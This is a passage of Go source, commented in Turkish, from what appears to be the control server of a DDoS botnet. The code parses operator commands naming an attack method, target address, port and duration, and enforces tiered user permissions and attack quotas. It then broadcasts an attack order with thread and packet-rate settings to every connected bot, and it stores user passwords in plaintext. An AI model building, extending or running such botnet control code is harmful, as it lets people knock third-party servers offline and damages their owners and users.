					hbar(colRem) + br + "\r\n"
				terminal.Write([]byte(botLine))
			}

		} else if line == "change_pass" {

			// Gunluk limit kontrolu (2/gun)
			if ok, used := checkAndIncrementChangePassLimit(username); !ok {
				terminal.Write([]byte(fmt.Sprintf("Gunluk sifre degistirme limitinize ulastiniz! (%d/%d) Yarin tekrar deneyin.\r\n", used, changePassDailyLimit)))
				continue
			}

			// 1. Mevcut sifreyi sor
			terminal.SetPrompt("Mevcut sifreniz: ")
			currentPassInput, cpErr := terminal.ReadLine()
			terminal.SetPrompt(currentPrompt)
			if cpErr != nil {
				// Limit sayacini geri al (giris iptal edildi)
				changePassCountersMu.Lock()
				today := time.Now().Format("2006-01-02")
				e := changePassCounters[username]
				if e.Date == today && e.Count > 0 {
					e.Count--
					changePassCounters[username] = e
				}
				changePassCountersMu.Unlock()
				continue
			}
			currentPassInput = strings.TrimSpace(currentPassInput)

			// Mevcut sifreyi dogrula
			usersMu.RLock()
			cpUser, cpExists := userMap[username]
			var storedPass string
			if cpExists {
				storedPass = cpUser.Password
			}
			usersMu.RUnlock()

			if !cpExists || currentPassInput != storedPass {
				// Yanlis sifre girildiyse sayaci geri al
				changePassCountersMu.Lock()
				today2 := time.Now().Format("2006-01-02")
				e2 := changePassCounters[username]
				if e2.Date == today2 && e2.Count > 0 {
					e2.Count--
					changePassCounters[username] = e2
				}
				changePassCountersMu.Unlock()
				terminal.Write([]byte("Mevcut sifre yanlis.\r\n"))
				continue
			}

			// 2. Yeni sifreyi sor
			terminal.SetPrompt("Yeni sifreniz: ")
			newPass1, np1Err := terminal.ReadLine()
			terminal.SetPrompt(currentPrompt)
			if np1Err != nil {
				changePassCountersMu.Lock()
				today3 := time.Now().Format("2006-01-02")
				e3 := changePassCounters[username]
				if e3.Date == today3 && e3.Count > 0 {
					e3.Count--
					changePassCounters[username] = e3
				}
				changePassCountersMu.Unlock()
				continue
			}
			newPass1 = strings.TrimSpace(newPass1)

			if newPass1 == "" {
				changePassCountersMu.Lock()
				today4 := time.Now().Format("2006-01-02")
				e4 := changePassCounters[username]
				if e4.Date == today4 && e4.Count > 0 {
					e4.Count--
					changePassCounters[username] = e4
				}
				changePassCountersMu.Unlock()
				terminal.Write([]byte("Sifre bos olamaz.\r\n"))
				continue
			}

			// 3. Yeni sifreyi tekrar sor (dogrulama)
			terminal.SetPrompt("Yeni sifrenizi tekrar girin: ")
			newPass2, np2Err := terminal.ReadLine()
			terminal.SetPrompt(currentPrompt)
			if np2Err != nil {
				changePassCountersMu.Lock()
				today5 := time.Now().Format("2006-01-02")
				e5 := changePassCounters[username]
				if e5.Date == today5 && e5.Count > 0 {
					e5.Count--
					changePassCounters[username] = e5
				}
				changePassCountersMu.Unlock()
				continue
			}
			newPass2 = strings.TrimSpace(newPass2)

			if newPass1 != newPass2 {
				changePassCountersMu.Lock()
				today6 := time.Now().Format("2006-01-02")
				e6 := changePassCounters[username]
				if e6.Date == today6 && e6.Count > 0 {
					e6.Count--
					changePassCounters[username] = e6
				}
				changePassCountersMu.Unlock()
				terminal.Write([]byte("Sifreler eslesmiyor. Lutfen tekrar deneyin.\r\n"))
				continue
			}

			// Sifreyi guncelle ve diske kaydet
			usersMu.Lock()
			if cpU2, ok2 := userMap[username]; ok2 {
				cpU2.Password = newPass1
			}
			usersMu.Unlock()
			scheduleSaveUsersToDisk()

			writeLog(adminLogFile, fmt.Sprintf("CHANGE_PASS user=%s", username))

			// Sifre degistikten sonra oturumu kapat
			terminal.Write([]byte("Sifreniz basariyla degistirildi. Guvenlik nedeniyle oturumunuz kapatiliyor...\r\n"))
			return

		} else if line == "exit" {

			terminal.Write([]byte("Gorusmek uzere.\r\n"))
			return

		} else if handleAdminCommand(line, terminal, username, currentPrompt) {

			// Admin/reseller komutu islendi, devam et

		} else {

			parts := strings.Fields(line)

			methodName := strings.ToUpper(parts[0])

			methodsMu.RLock()
			method, exists := methods[methodName]
			methodsMu.RUnlock()

			if exists {

				// Vip/Star bayrak ve rol bazli method erisim kontrolu
				usersMu.RLock()
				cmdU, cmdUExists := userMap[username]
				var userVip, userStar bool
				var cmdUserRole string
				if cmdUExists {
					userVip = cmdU.Vip
					userStar = cmdU.Star
					cmdUserRole = cmdU.Role
				}
				usersMu.RUnlock()

				allowed := false
				// owner ve admin her methoda erisebilir
				if cmdUserRole == "owner" || cmdUserRole == "admin" {
					allowed = true
				} else if userVip && method.Vip {
					allowed = true
				} else if userStar && method.Star {
					allowed = true
				} else {
					allowed = method.User
				}

				if !allowed {
					globalTemplatesMu.RLock()
					npTmpl := globalNoPermissionTemplate
					globalTemplatesMu.RUnlock()
					npMsg := strings.TrimRight(npTmpl, "\r\n")
					terminal.Write([]byte(npMsg + "\r\n"))
					continue
				}

				if len(parts) != 4 {
					globalTemplatesMu.RLock()
					mpTmpl := globalMissingParamsTemplate
					globalTemplatesMu.RUnlock()
					mpMsg := strings.NewReplacer(
						"[method]", parts[0],
					).Replace(mpTmpl)
					mpMsg = strings.TrimRight(mpMsg, "\r\n")
					terminal.Write([]byte(mpMsg + "\r\n"))
					continue
				}

				target := parts[1]
				portStr := parts[2]
				timeStr := parts[3]

				// --- target_format dogrulamasi ---
				// method.TargetFormat: "ip", "http", "https"
				switch strings.ToLower(method.TargetFormat) {
				case "ip":
					// Sadece ham IP adresi kabul edilir; URL girilmemeli
					if strings.HasPrefix(target, "http://") || strings.HasPrefix(target, "https://") {
						terminal.Write([]byte(fmt.Sprintf(
							"[!] Bu method icin sadece IP adresi girilmelidir (URL degil).\r\n    Kullanim: %s <ip> <port> <time>\r\n",
							methodName,
						)))
						continue
					}
					if net.ParseIP(target) == nil {
						terminal.Write([]byte(fmt.Sprintf(
							"[!] Gecersiz IP adresi: %s\r\n    Kullanim: %s <ip> <port> <time>\r\n",
							target, methodName,
						)))
						continue
					}
				case "http":
					// Sadece http:// ile baslayan URL kabul edilir
					if !strings.HasPrefix(target, "http://") {
						terminal.Write([]byte(fmt.Sprintf(
							"[!] Bu method icin hedef http:// ile baslamalidir.\r\n    Kullanim: %s http://<host> <port> <time>\r\n",
							methodName,
						)))
						continue
					}
				case "https":
					// Sadece https:// ile baslayan URL kabul edilir
					if !strings.HasPrefix(target, "https://") {
						terminal.Write([]byte(fmt.Sprintf(
							"[!] Bu method icin hedef https:// ile baslamalidir.\r\n    Kullanim: %s https://<host> <port> <time>\r\n",
							methodName,
						)))
						continue
					}
				}
				// --- target_format dogrulamasi sonu ---

				// --- Blacklist kontrolu ---
				if blacklisted, blMsg := isBlacklisted(target, method.TargetFormat); blacklisted {
					terminal.Write([]byte(blMsg + "\r\n"))
					continue
				}
				// --- Blacklist kontrolu sonu ---

				portInt, portErr := strconv.Atoi(portStr)
				if portErr != nil || portInt < 0 || portInt > 65535 {
					terminal.Write([]byte(fmt.Sprintf(
						"[!] Gecersiz port degeri: '%s'. Lutfen 0-65535 arasinda bir sayi girin (0 = varsayilan port).\r\n",
						portStr,
					)))
					continue
				}

				// Port 0 girilirse method'un varsayilan portu kullanilir.
				if portInt == 0 {
					portInt = method.DefaultPort
				}

				timeInt, timeErr := strconv.Atoi(timeStr)
				if timeErr != nil || timeInt <= 0 {
					terminal.Write([]byte(fmt.Sprintf(
						"[!] Gecersiz sure degeri: '%s'. Lutfen pozitif bir sayi girin. (Min: %ds, Max: %ds)\r\n",
						timeStr, method.MinTime, method.MaxTime,
					)))
					continue
				}

				if timeInt < method.MinTime {
					terminal.Write([]byte(fmt.Sprintf(
						"[!] Sure cok kisa! Minimum sure: %ds. Girdiginiz: %ds\r\n",
						method.MinTime, timeInt,
					)))
					continue
				}

				if timeInt > method.MaxTime {
					terminal.Write([]byte(fmt.Sprintf(
						"[!] Sure cok uzun! Maksimum sure: %ds. Girdiginiz: %ds\r\n",
						method.MaxTime, timeInt,
					)))
					continue
				}

				// Kullanicinin max_time, concurrent ve cooldown limitlerini al
				userMaxTime, userConcurrent, userCooldown := getUserLimits(username)

				// Cooldown kontrolu — daily limit arttirilmadan once yapilir; basarisiz
				// olursa sayac yanlis azalmaz.
				if ok, remaining := checkCooldown(username, userCooldown); !ok {
					globalTemplatesMu.RLock()
					cdTmpl := globalCooldownTemplate
					globalTemplatesMu.RUnlock()
					cdMsg := strings.NewReplacer(
						"[remaining]", fmt.Sprint(remaining),
					).Replace(cdTmpl)
					cdMsg = strings.TrimRight(cdMsg, "\r\n")
					terminal.Write([]byte(cdMsg + "\r\n"))
					continue
				}

				// max_time kontrolu — daily limit arttirilmadan once yapilir.
				if userMaxTime > 0 && timeInt > userMaxTime {
					terminal.Write([]byte(fmt.Sprintf("Maksimum saldiri suresini astiniz! Limitiniz: %ds, Istediginiz: %ds\r\n", userMaxTime, timeInt)))
					continue
				}

				// Gunluk saldiri limiti kontrolu ve atomik sayac artisi.
				// Tum on-kontroller gecildikten sonra yapilir; bu noktadan sonra
				// basarisiz olan durumlar sayaci decrementDailyCounter ile geri alir.
				// check ve increment tek kilit blogu icinde yapilir — race condition onlenir.
				if ok, used, limit := checkAndIncrementDailyLimit(username); !ok {
					terminal.Write([]byte(fmt.Sprintf("Gunluk saldiri limitinize ulastiniz! (%d/%d)\r\n", used, limit)))
					continue
				}

				// Saldiri engelleme kontrolu
				if isAttacksDisabled() {
					decrementDailyCounter(username)
					terminal.Write([]byte("[!] Saldirilар sistem yoneticisi tarafindan gecici olarak devre disi birakilmistir.\r\n"))
					continue
				}

				attack := OngoingAttack{
					Username: username,
					Method:   methodName,
					Target:   target,
					Port:     portInt,
					Time:     timeInt,
					StartAt:  time.Now(),
				}

				// Hem global limit hem per-user concurrent limiti atomik olarak kontrol et.
				// tryAddOngoing basarisiz olursa daily limit sayacini geri al — kullanici
				// saldiri gonderemedi, sayacin azalmamasi gerekir.
				configMu.RLock()
				currentMaxAttack := runtimeMaxAttack
				configMu.RUnlock()
				attackID, ok, limitReason, limitCurrent, limitMax := tryAddOngoing(attack, currentMaxAttack, userConcurrent)
				if !ok {
					decrementDailyCounter(username)
					var limitMsg string
					globalTemplatesMu.RLock()
					switch limitReason {
					case "global_limit":
						tmplGL := globalGlobalLimitTemplate
						globalTemplatesMu.RUnlock()
						limitMsg = strings.NewReplacer(
							"[current]", fmt.Sprint(limitCurrent),
							"[max]", fmt.Sprint(limitMax),
						).Replace(tmplGL)
					case "concurrent_limit":
						tmplCL := globalConcurrentLimitTemplate
						globalTemplatesMu.RUnlock()
						limitMsg = strings.NewReplacer(
							"[current]", fmt.Sprint(limitCurrent),
							"[max]", fmt.Sprint(limitMax),
						).Replace(tmplCL)
					default:
						globalTemplatesMu.RUnlock()
						limitMsg = limitReason
					}
					limitMsg = strings.TrimRight(limitMsg, "\r\n")
					terminal.Write([]byte(limitMsg + "\r\n"))
					continue
				}

				cmd := fmt.Sprintf("ATTACK|%s|%s|%d|%d|%d|%d\n",
					methodName,
					target,
					portInt,
					timeInt,
					method.ThreadCount,
					method.PPS)

				var deadBots []string
				bots.Range(func(key, value interface{}) bool {
					bot := value.(*BotInfo)
					bot.Mu.Lock()
					if _, err := bot.Conn.Write([]byte(cmd)); err != nil {
						// (terminal log susturuldu)
						bot.Conn.Close()
						deadBots = append(deadBots, key.(string))
					}
					bot.Mu.Unlock()
					return true
				})
				for _, key := range deadBots {
					bots.Delete(key)
				}

				// Update user's attack stats in memory and persist to disk
				incrementUserAttack(username)
				writeLog(attackLogFile, fmt.Sprintf("ATTACK user=%s method=%s target=%s port=%d time=%d", username, methodName, target, portInt, timeInt))

				go func(id int, duration int) {
					time.Sleep(time.Duration(duration) * time.Second)
					removeOngoing(id)
				}(attackID, timeInt)

				// attack_sent.tfx ile saldiri gonderildi mesajini render et (IP lookup async yapilir)
				go func(mth, tgt string, prt, tim int) {
					globalTemplatesMu.RLock()
					tmpl := globalAttackSentTemplate
					globalTemplatesMu.RUnlock()
					rendered := renderAttackSent(tmpl, mth, tgt, prt, tim)
					rendered = replace(rendered)
					rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
					rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
					terminal.Write([]byte(rendered))
				}(methodName, target, portInt, timeInt)

			} else {

				globalTemplatesMu.RLock()
				icTmpl := globalInvalidCommandTemplate
				globalTemplatesMu.RUnlock()
				icMsg := strings.NewReplacer(
					"[command]", line,
				).Replace(icTmpl)
				icMsg = strings.TrimRight(icMsg, "\r\n")
				terminal.Write([]byte(icMsg + "\r\n"))

			}
		}

		globalTemplatesMu.RLock()
		tmpl := globalPromptTemplate
		globalTemplatesMu.RUnlock()
		newPrompt := replace(tmpl)
		currentPrompt = newPrompt
		terminal.SetPrompt(currentPrompt)

		newTitle := replace(getTitleTemplate())
		terminal.Write([]byte(fmt.Sprintf("\033]0;%s\007", newTitle)))
	}

}